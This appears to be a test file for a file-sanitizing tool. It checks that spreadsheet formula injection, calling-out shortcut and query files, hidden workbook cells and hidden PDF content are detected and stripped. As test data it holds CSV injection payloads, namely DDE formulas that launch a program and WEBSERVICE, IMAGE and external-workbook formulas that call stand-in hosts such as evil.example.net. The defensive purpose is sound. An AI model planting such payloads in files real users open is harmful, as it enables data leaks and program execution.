"""What a spreadsheet program computes in a plain text table, the cells a workbook does not show, and the parts of a
PDF that no page shows. Runs in the sandbox image:

  docker run --rm --network none --memory 2g -v "$PWD:/repo" -w /repo --entrypoint /opt/unburnt/bin/python3 \
    unburnt-sandbox:dev tests/test_tables.py
"""
import io
import json
import subprocess
import sys
import tempfile
from pathlib import Path

import openpyxl
import pymupdf
from openpyxl.styles import Font, PatternFill

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "sandbox"))
from unburnt import clean, inspect_file  # noqa: E402

T = Path(tempfile.mkdtemp())
(T / "clean").mkdir()
fails = 0


def check(what, ok, got=""):
    global fails
    fails += not ok
    print("ok  " if ok else "FAIL", what, "" if ok else ascii(got)[:900], flush=True)


def look(name, data):
    (T / name).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
    return inspect_file.inspect(T / name)


def calls(r):
    return [f for f in r.findings if f.kind == "call_home" and f.severity == "high"]


def stripped(name):
    return Path(clean.strip(T / name, T / "clean")["output"])


# ---------- formulas in text
SPLIT = '=WEBSERVICE("http://"&"tracker."&"example.net/x")'
q = lambda f: '"' + f.replace('"', '""') + '"'  # noqa: E731
for what, name, body in (
        ("in quotes, its address in three parts", "a.csv", f"Name,Hours\nPump crew,212\nTotal,{q(SPLIT)}\n"),
        ("that starts a program", "b.csv", "Name,Hours\nTotal,=cmd|'/c calc'!A1\n"), ("that starts a program behind a plus", "b2.csv", "Name\n+cmd|'/c calc'!A1\n"),
        ("behind an @", "c.csv", f"Name\n{q('@' + SPLIT[1:])}\n"), ("behind a minus", "d.csv", f"Name\n{q('-' + SPLIT[1:])}\n"),
        ("with a space after the sign", "d2.csv", 'Name\n"= IMAGE(""http://tracker.example.net/x"")"\n'), ("with semicolons between the cells", "e.csv", f"Name;Hours\nTotal;{SPLIT}\n"),
        ("with tabs between the cells", "f.tsv", f"Name\tHours\nTotal\t{SPLIT}\n"), ("in a .txt with tabs", "g.txt", f"Name\tHours\nTotal\t{SPLIT}\n"),
        ("written the way Excel saves Unicode text", "h.txt", f"Name\tHours\nTotal\t{SPLIT}\n".encode("utf-16")), ("in a UTF-16 .csv", "h2.csv", f"Name\tHours\nTotal\t{SPLIT}\n".encode("utf-16")),
        ("with old Mac line ends", "i.csv", f"Name,Hours\rTotal,{q(SPLIT)}\r"), ("that reads another workbook on a web page", "j.csv", "Name\n='http://evil.example.net/x/[a.xlsx]S'!A1\n"),
        ("behind an empty string", "k.csv", f"Name\n{q('=' + chr(34) * 2 + '&' + SPLIT[1:])}\n"), ("in full-width letters' sign", "l.csv", f"Name\n{q(chr(0xff1d) + SPLIT[1:])}\n"),
        ("in a table that starts like a web page", "m.csv", f"<html>,b\nTotal,{q(SPLIT)}\n")):
    r = look(name, body)
    check(f"a formula {what} is a tracker", len(calls(r)) == 1, r.findings)
    copy = stripped(name)
    left = inspect_file.inspect(copy)
    text = inspect_file.decoded(copy.read_bytes())
    check("   and in the copy it is words", not calls(left) and "'" in text and not inspect_file.formulas(text, True) and "Name" in text or "<html>" in text and not calls(left), (text, left.findings))
look("server.csv", "Name\n='\\\\evil.example.net\\x\\[a.xlsx]S'!A1\n")
check("a formula that reads a workbook on a server leaves the server's name behind, so that copy fails its check", calls(inspect_file.inspect(stripped("server.csv"))))
table = 'Item,Q3,Q4,Phone,Code\nPump,-5,+3.2%,+1 613 555 0100,="007"\n"Valve, brass","-1,234.50",-,- to check,"=""0042"""\nHose,-5 (est),@dana,a = b,2026-12-14\n'
r = look("plain.csv", table)
check("numbers, phones, dashes, handles and codes in quotes are not formulas", not r.findings and stripped("plain.csv").read_text(encoding="utf-8") == table, (r.findings, inspect_file.formulas(table, True)))
r = look("sum.csv", "Item,Paid\nPump,12\nTotal,=SUM(B2:B2)\n")
check("a sum is mentioned and is no tracker", [(f.kind, f.severity) for f in r.findings] == [("note", "low")], r.findings)
check("   and the copy has it as words", stripped("sum.csv").read_text(encoding="utf-8") == "Item,Paid\nPump,12\nTotal,'=SUM(B2:B2)\n")
letter = "Dear all,\n\n- the pumps (see the list)\n- the valves\n=====\n+ one more thing (urgent)\nWe agreed = nothing.\n"
r = look("letter.txt", letter)
check("a list in a letter is not a table", not r.findings and stripped("letter.txt").read_text(encoding="utf-8") == letter, r.findings)
look("old.csv", "Nom,Heures\nHélène,=SUM(1)\n".encode("cp1252"))
check("the letters of an older Windows program survive", "Hélène,'=SUM(1)" in stripped("old.csv").read_text(encoding="utf-8"), stripped("old.csv").read_bytes())
look("own.csv", f"sep=~\nName~Hours\nTotal~{SPLIT}\n")
for name in ("own.csv", "page.md", "run.bat"):
    if not (T / name).exists():
        (T / name).write_text("![x](http://tracker.example.net/p.png)\n" if name == "page.md" else "@echo off\nstart calc\n")
    try:
        got = stripped(name).name
    except RuntimeError as e:
        got = e
    check(f"{name} does not keep its own format", isinstance(got, RuntimeError), got)
    check("   and leaves no copy behind", not list((T / "clean").glob(f"{Path(name).stem}*")), list((T / "clean").iterdir()))
for name, body in (("link.url", "[InternetShortcut]\r\nURL=http://tracker.example.net/x\r\n"), ("q.iqy", "WEB\r\n1\r\nhttp://tracker.example.net/x\r\n"), ("s.slk", f"ID;PWXL;N;E\r\nC;Y1;X1;K0;E{SPLIT[1:]}\r\nE\r\n")):
    check(f"{name}: opening it calls out, and the note says so", len(calls(look(name, body))) == 1, look(name, body).findings)

# ---------- the whole way: scan, copy, check, note
box = T / "desk" / "inbox"
box.mkdir(parents=True)
(box / "overtime.csv").write_text(f"Name,Hours\nPump crew,212\nTotal,{q(SPLIT)}\n")


def tool(*args):
    d = subprocess.run([sys.executable, "-m", "unburnt", *args], capture_output=True, text=True, cwd=ROOT / "sandbox", timeout=300)
    return d.stdout + d.stderr


said = tool("scan", str(box)) + tool("clean", "--mode", "strip", "--out", str(T / "desk" / "clean"), str(box / "overtime.csv")) + tool("notes", str(box))
note = (T / "desk" / "notes" / "overtime.csv.md").read_text(encoding="utf-8")
check("the note on such a table says it would have called home", "WEBSERVICE" in note.split("Would call home:")[1].split("Could identify")[0], (note, said[-900:]))
check("and its copy passes the check", "0 high findings remain" in said and (T / "desk" / "clean" / "overtime.unburnt.csv").read_text().count("'=WEBSERVICE") == 1, said[-900:])


# ---------- cells nobody sees
def book(change):
    wb, f = openpyxl.Workbook(), io.BytesIO()
    ws = wb.active
    for row in (["Item", "Cost"], ["Pump", 1200], ["Valve", 0], ["Exported by jwhitcombe", 77]):
        ws.append(row)
    change(ws)
    wb.save(f)
    return f.getvalue()


def all_of(ws, **what):
    for c in ws[4]:
        for k, v in what.items():
            setattr(c, k, v)


def shown(name):
    ws = openpyxl.load_workbook(stripped(name)).active
    return [c for row in ws.iter_rows(values_only=True) for c in row if c is not None]


for what, how in (("white on white", dict(font=Font(color="FFFFFFFF"))), ("in the theme's white", dict(font=Font(color=openpyxl.styles.colors.Color(theme=0)))),
                  ("almost white", dict(font=Font(color="FFFEFEFE"))), ("in a format that shows nothing", dict(number_format=";;;"))):
    r = look("cells.xlsx", book(lambda ws: all_of(ws, **how)))
    check(f"cells {what} are found", [f.excerpt for f in r.findings if f.detail.startswith("cells that nobody sees")] == ["Exported by jwhitcombe; 77"], r.findings)
    check("   and are not in the copy", shown("cells.xlsx") == ["Item", "Cost", "Pump", 1200, "Valve", 0], shown("cells.xlsx"))
r = look("bar.xlsx", book(lambda ws: all_of(ws, font=Font(color="FFFFFFFF"), fill=PatternFill("solid", fgColor="FF203040"))))
check("white words on a dark bar are ordinary, and stay", not any("nobody sees" in f.detail for f in r.findings) and "Exported by jwhitcombe" in shown("bar.xlsx"), r.findings)
r = look("nought.xlsx", book(lambda ws: [setattr(c, "number_format", "0;;;@") for row in ws for c in row]))
check("a format that leaves out noughts hides no words", not any("nobody sees" in f.detail for f in r.findings) and "Exported by jwhitcombe" in shown("nought.xlsx"), (r.findings, shown("nought.xlsx")))


# ---------- parts of a PDF that no page shows
def paper(change):
    d = pymupdf.open()
    page = d.new_page()
    page.insert_text((72, 72), "The board met on Tuesday.")
    change(d, page)
    return d.tobytes()


def layer(on):
    def put(d, page):
        page.insert_text((72, 200), "Printed for Dana Whitfield", oc=d.add_ocg("Recipient", on=on))
    return put


def crop(d, page, turn=0):
    page.insert_text((300, 780), "Printed for Dana Whitfield")
    page.set_cropbox(pymupdf.Rect(40, 40, 500, 700))
    page.set_rotation(turn)


hidden = lambda r, w: [f.excerpt for f in r.findings if f.kind == "hidden_content" and w in f.detail]  # noqa: E731
r = look("off.pdf", paper(layer(False)))
check("a layer that is switched off is found", hidden(r, "switched off") == ["Recipient"], r.findings)
check("a layer that is on is ordinary", not hidden(look("on.pdf", paper(layer(True))), "switched off"))
for turn in (0, 90):
    r = look("crop.pdf", paper(lambda d, page: crop(d, page, turn)))
    check(f"words outside a cropped page are found, page turned by {turn}", hidden(r, "outside the part") == ["Printed for Dana Whitfield"], r.findings)
r = look("fits.pdf", paper(lambda d, page: page.set_cropbox(pymupdf.Rect(40, 40, 500, 700))))
check("a crop that leaves out no words is ordinary", not hidden(r, "outside the part"), r.findings)
print(f"failures: {fails}")
sys.exit(bool(fails))
